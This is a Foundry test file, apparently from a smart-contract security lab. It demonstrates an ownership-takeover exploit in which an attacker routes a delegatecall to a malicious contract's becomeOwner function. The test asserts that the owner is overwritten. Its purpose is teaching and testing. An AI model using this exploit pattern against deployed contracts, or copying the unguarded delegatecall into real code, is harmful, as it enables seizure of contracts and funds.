// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../vulnerable/DelegateCallVulnerable.sol";
import "../attacks/DelegateCallAttack.sol";

contract DelegateCallTest is Test {
    DelegateCallVulnerable public vulnerable;
    DelegateCallAttack public attacker;

    address public owner = address(0x1);
    address public attackerUser = address(0x2);

    function setUp() public {
        // Deploy vulnerable contract as the owner.
        vm.prank(owner);
        vulnerable = new DelegateCallVulnerable();

        // Deploy malicious implementation.
        attacker = new DelegateCallAttack();
    }

    function testDelegateCallAttack() public {
        // Confirm the legitimate owner.
        assertEq(vulnerable.owner(), owner);

        // Attacker executes malicious code through delegatecall.
        vm.prank(attackerUser);

        vulnerable.execute(
            address(attacker),
            abi.encodeWithSelector(
                DelegateCallAttack.becomeOwner.selector
            )
        );

        // The vulnerable contract's owner has been overwritten.
        assertEq(vulnerable.owner(), attackerUser);
    }
}
